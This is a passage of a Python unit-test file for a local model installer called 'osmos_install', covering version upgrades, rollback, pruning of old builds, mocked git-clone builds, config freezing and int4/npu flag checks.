    def test_own_version(self):  # the checkout's: include/osmos/version.h's
        self.assertRegex(osmos_install.own_version(), r"^[0-9]+\.[0-9]+\.[0-9]+$")

    def test_rows_chosen_and_a_changed_row_left(self):
        with tempfile.TemporaryDirectory() as d:
            h, rig_home, pack = self.layout(d)
            self.fake_build(h, "0.9.2")
            self.assertEqual(sorted(m["id"] for m in versions.upgrade(rig_home, h, "0.9.2", "all", log=lambda m: None)),
                             ["new", "old"])
            with self.assertRaises(versions.VersionError):
                versions.pick(list(self.rows(rig_home).values()), "other", ["0.9.2"])  # not a versioned row
            rows = list(self.rows(rig_home).values())
            for r in rows:
                if r["id"] == "old":
                    r["command"] = "edited by hand"
            with open(os.path.join(rig_home, "models.json"), "w") as f:
                json.dump(rows, f)
            said = []
            self.assertEqual(versions.rollback(rig_home, h, log=said.append), ["new"])
            self.assertTrue(any("changed since" in m for m in said))
            self.assertEqual(self.rows(rig_home)["old"]["command"], "edited by hand")

    def test_build(self):
        with tempfile.TemporaryDirectory() as d:
            h = os.path.join(d, "osmos")
            calls = []

            def run(cmd, cwd=None, **kw):
                calls.append(cmd)
                if cmd[:2] == ["git", "clone"]:
                    api = os.path.join(cmd[-1], "bin", "osmos-api")
                    os.makedirs(os.path.dirname(api))
                    put(api, b"#!/bin/sh\necho osmos 0.9.2\n")
                    os.chmod(api, 0o755)
                return subprocess.run(cmd, capture_output=True, text=True) if cmd[0].endswith("osmos-api") else \
                    subprocess.CompletedProcess(cmd, 0, "", "")
            at = versions.build(h, "0.9.2", "repo", run=run, log=lambda m: None)
            self.assertEqual(at, os.path.join(h, "0.9.2"))
            self.assertIn(["git", "clone", "--depth", "1", "--branch", "v0.9.2", "repo", at + ".osmos-tmp"], calls)
            self.assertFalse(os.path.exists(at + ".osmos-tmp"))
            n = len(calls)
            versions.build(h, "0.9.2", "repo", run=run, log=lambda m: None)  # built already: its --version alone
            self.assertEqual(len(calls), n + 1)
            fail = lambda cmd, cwd=None, **kw: subprocess.CompletedProcess(cmd, 1, "", "no such tag")  # noqa: E731
            with self.assertRaises(versions.VersionError):
                versions.build(h, "0.9.3", "repo", run=fail, log=lambda m: None)
            self.assertFalse(os.path.exists(os.path.join(h, "0.9.3")))

    def test_latest_and_prune(self):
        out = "a\trefs/tags/v0.9.0\nb\trefs/tags/v0.10.1\nc\trefs/tags/v0.9.2\nd\trefs/tags/vbad\n"
        self.assertEqual(versions.latest("r", run=lambda *a, **k: subprocess.CompletedProcess(a, 0, out, "")), "0.10.1")
        with tempfile.TemporaryDirectory() as d:
            h, rig_home, pack = self.layout(d)
            self.fake_build(h, "0.5.9")
            self.fake_build(h, "0.9.2")
            self.assertEqual(versions.unused(rig_home, h), ["0.5.9"])  # 0.9.2 the newest: kept whatever
            versions.prune(rig_home, h, False, log=lambda m: None)
            self.assertTrue(os.path.isdir(os.path.join(h, "0.5.9")))
            versions.prune(rig_home, h, True, log=lambda m: None)
            self.assertFalse(os.path.exists(os.path.join(h, "0.5.9")))

    def test_prune_keeps_what_a_rollback_needs(self):  # 0.11.2: prune then rollback left rows on a deleted build
        with tempfile.TemporaryDirectory() as d:
            h, rig_home, pack = self.layout(d)
            self.fake_build(h, "0.9.2")
            versions.upgrade(rig_home, h, "0.9.2", log=lambda m: None)  # "new" 0.9.1 -> 0.9.2
            self.assertNotIn("0.9.1", versions.unused(rig_home, h))  # its rollback's version: not unused
            versions.prune(rig_home, h, True, log=lambda m: None)
            self.assertTrue(os.path.isdir(os.path.join(h, "0.9.1")))
            versions.rollback(rig_home, h, log=lambda m: None)
            self.assertIn("/0.9.1/", self.rows(rig_home)["new"]["command"])
            self.assertIn("0.9.1", versions.rows_on(list(self.rows(rig_home).values())))  # its row back on it
            # a build gone all the same (removed by hand): the rollback leaves the row where it is, and says so
            versions.upgrade(rig_home, h, "0.9.2", log=lambda m: None)
            shutil.rmtree(os.path.join(h, "0.9.1"))
            said = []
            versions.rollback(rig_home, h, log=said.append)
            self.assertIn("/0.9.2/", self.rows(rig_home)["new"]["command"])
            self.assertTrue(any("0.9.1" in m and "gone" in m for m in said))

    def test_rig_again_refreezes_its_own_version(self):  # 0.11.2: --rig again with another --ctx kept the first's
        with tempfile.TemporaryDirectory() as d:
            h, rig_home, pack = self.layout(d)
            cfg = os.path.join(pack, "osmos.json")
            _, frozen = osmos_install.rig_target(cfg, "0.9.1", h, dev=False, build=lambda hh, v: None)
            with open(cfg, "w") as f:
                json.dump({"pack": "p", "model": "/m.gguf", "max_context": 8192}, f)
            osmos_install.rig_target(cfg, "0.9.1", h, dev=False, build=lambda hh, v: None)
            with open(frozen) as f:
                self.assertEqual(json.load(f)["max_context"], 8192)
            self.fake_build(h, "0.9.2")  # an upgrade's freeze still written once: a later key never reaches it
            versions.freeze(cfg, "0.9.2")
            with open(cfg, "w") as f:
                json.dump({"pack": "p", "model": "/m.gguf", "max_context": 8192, "later": 1}, f)
            with open(versions.freeze(cfg, "0.9.2")) as f:
                self.assertNotIn("later", json.load(f))

    def test_register_keeps_a_rows_other_keys(self):
        with tempfile.TemporaryDirectory() as d:
            cfg = {"pack": "t", "max_context": 65536}
            rig.register(d, cfg, "/api", "/c.json", False, ROW)
            with open(os.path.join(d, "models.json")) as f:
                rows = json.load(f)
            rows[0]["mine"] = "kept"
            with open(os.path.join(d, "models.json"), "w") as f:
                json.dump(rows, f)
            rig.register(d, cfg, "/api2", "/c.json", False, ROW)
            with open(os.path.join(d, "models.json")) as f:
                r = json.load(f)[0]
            self.assertEqual((r["mine"], r["command"].split()[0]), ("kept", "/api2"))


class Int4(unittest.TestCase):
    def _manifest(self, d, extra_settings=None):
        s1 = os.path.join(d, "src", "m-00001-of-00001.gguf")
        os.makedirs(os.path.dirname(s1), exist_ok=True)
        gguf(s1, 1, 1, b"weights" * 256)
        st = {"max_context": 65536, "max_tokens": 4096}
        if extra_settings:
            st.update(extra_settings)
        return {
            "version": 1,
            "rig": RIG_PIN,
            "files": {"s1": entry(s1)},
            "packs": {"p": {"title": "P", "shards": ["s1"], "table": None, "picks": None, "drafter": [],
                            "overlay": None, "settings": st, "rig": ROW}},
        }

    def test_flag_and_layout(self):
        self.assertTrue(osmos_install.parser().parse_args(["muse-glimmer-1.5", "--int4"]).int4)
        self.assertFalse(osmos_install.parser().parse_args(["muse-glimmer-1.5"]).int4)
        with tempfile.TemporaryDirectory() as d:
            m = self._manifest(d)
            models = os.path.join(d, "models")
            cfg_path = layout.lay(m, "p", models, [os.path.join(d, "src")], False, False, None, int4=True)
            cfg = layout.read_config(cfg_path)
            self.assertIs(cfg.get("int4"), True)
            # Without int4, key is absent
            cfg_path2 = layout.lay(m, "p", models, [os.path.join(d, "src")], False, False, None, int4=False)
            self.assertNotIn("int4", layout.read_config(cfg_path2))
            cfg_path3 = layout.lay(m, "p", models, [os.path.join(d, "src")], False, False, None, int4="dense")
            self.assertEqual(layout.read_config(cfg_path3).get("int4"), "dense")

    def test_dense_flag(self):
        self.assertTrue(osmos_install.parser().parse_args(["muse-glimmer-1.5", "--int4-dense"]).int4_dense)
        with mock.patch.object(sys, "argv", ["osmos_install.py", "osmos1.7b-q8", "--int4", "--int4-dense",
                                             "--dry-run"]):
            with self.assertRaises(SystemExit) as cm:
                osmos_install.run()
        self.assertIn("--int4 --int4-dense", str(cm.exception))

    def test_strips_int8_false_for_int4(self):
        # Packs like inkling-2-mini ship "int8": False in pack settings; --int4 strips it so osmos-serve accepts it
        with tempfile.TemporaryDirectory() as d:
            m = self._manifest(d, extra_settings={"int8": False})
            models = os.path.join(d, "models")
            cfg_path = layout.lay(m, "p", models, [os.path.join(d, "src")], False, False, None, int4=True)
            cfg = layout.read_config(cfg_path)
            self.assertIs(cfg.get("int4"), True)
            self.assertNotIn("int8", cfg)

    def test_refuses_int4_with_npu(self):
        with tempfile.TemporaryDirectory() as d:
            m = self._manifest(d)
            with self.assertRaisesRegex(layout.LayoutError, "int4.*npu"):
                layout.lay(m, "p", os.path.join(d, "models"), [os.path.join(d, "src")], False, False, None,
                           npu=True, int4=True)
            with mock.patch.object(sys, "argv", ["osmos_install.py", "osmos1.7b-q8", "--int4", "--npu", "--dry-run"]):
                with self.assertRaises(SystemExit) as cm:
                    osmos_install.run()
            self.assertIn("--int4 --npu", str(cm.exception))

    def test_refuses_q5k_dense_with_npu_lfm3(self):
        m = manifest.load(os.path.join(os.path.dirname(osmos_install.__file__), "packs.json"))
        a_lfm = osmos_install.parser().parse_args(["osmos1.7b-q8", "--npu", "--q5k-dense"])
        with self.assertRaises(SystemExit) as cm:
            osmos_install.q5k_dense_ask(m, a_lfm)
        self.assertIn("--q5k-dense --npu osmos1.7b-q8", str(cm.exception))
        # npu-ds (DS4 routed experts only) remains compatible with --q5k-dense
        a_ds = osmos_install.parser().parse_args(["osmos-evo-1214-s", "--npu", "--q5k-dense"])
        osmos_install.q5k_dense_ask(m, a_ds)


if __name__ == "__main__":
    unittest.main()
